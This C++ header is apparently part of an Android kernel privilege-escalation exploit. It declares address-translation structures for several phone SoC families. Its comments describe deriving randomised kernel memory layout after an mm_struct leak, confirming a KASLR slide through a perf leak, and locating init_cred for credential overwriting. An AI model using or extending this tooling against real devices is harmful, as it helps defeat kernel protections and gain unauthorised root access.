#ifndef LSPRIVILEGE_ADDRESS_SPACE_H
#define LSPRIVILEGE_ADDRESS_SPACE_H

#include "profile/model.h"
#include "kernel/target_constants.hpp"
#include <optional>

#include <cstdint>

namespace lsprivilege::memory {
    enum class SocFamily : int32_t {
        Qcom = 0,
        Mtk,
        Xring,
        Google,
    };

    /* Addresses derived once from an immutable target profile and the device SoC.
 * This is the authoritative input for image-to-direct-map translation. */
    struct ResolvedAddresses {
        SocFamily soc;
        target::KernelAddress<target::PhysicalAddressDomain> kernel_phys_load;
        /* DRAM base (linear-map PHYS_OFFSET). Defaults to the compiled
         * P0_PHYS_OFFSET; a profile may override it via kernel_phys_offset. */
        uintptr_t phys_offset = 0;
        /* arm64 4.14 randomizes memstart_addr at boot ((1 - k) GiB, k in
         * 0..247). After the mm_struct leak the exploit derives the smallest
         * safe candidate k and stores (k - 1) GiB here; every data_alias()
         * result is shifted by it. Zero keeps the static P0 translation. */
        uintptr_t direct_map_shift = 0;
        /* 4.14 memstart k resolved by the first prepare in this process. The
         * randomisation is constant for a boot, so W2/W3/retry prepares must
         * reuse the locked k instead of re-deriving it from a fresh leak
         * (whose candidate window can slide by a slot). */
        uint32_t memstart_k = 0;
        bool memstart_k_locked = false;
        /* KASLR transition: when the perf IP leak verifies a slide, every
         * data_alias()/data_alias_checked() returns nominal_image + kaslr_slide
         * (image mapping) instead of an image->direct-map translation, and the
         * memstart candidate path is bypassed. Direct-only consumers keep using
         * the raw address rather than data_alias(). */
        uintptr_t kaslr_slide = 0;
        bool image_alias_enabled = false;
        target::KernelAddress<target::ImageAddressDomain> init_cred_image;

        int32_t init(const lsprivilege::profile::TargetProfile *profile);

        int32_t init_for_soc(const lsprivilege::profile::TargetProfile *profile, SocFamily family);

        uintptr_t data_alias(uintptr_t image_addr) const;

        /* Enable image-mapping aliases for all subsequent data_alias() calls.
         * The perf leak validates alignment/range and multi-symbol agreement. */
        void enable_image_alias(uintptr_t slide) noexcept;

        std::optional<target::KernelAddress<target::DirectMapAddressDomain> > data_alias_checked(
            target::KernelAddress<target::ImageAddressDomain> image_address) const noexcept;

        [[nodiscard]] uint64_t phys_load() const {
            return kernel_phys_load.value();
        }

        [[nodiscard]] uintptr_t init_cred_image_addr() const {
            return init_cred_image.value();
        }

        [[nodiscard]] const char *soc_name(const lsprivilege::profile::TargetProfile *profile) const;
    };
} // namespace lsprivilege::memory

#endif
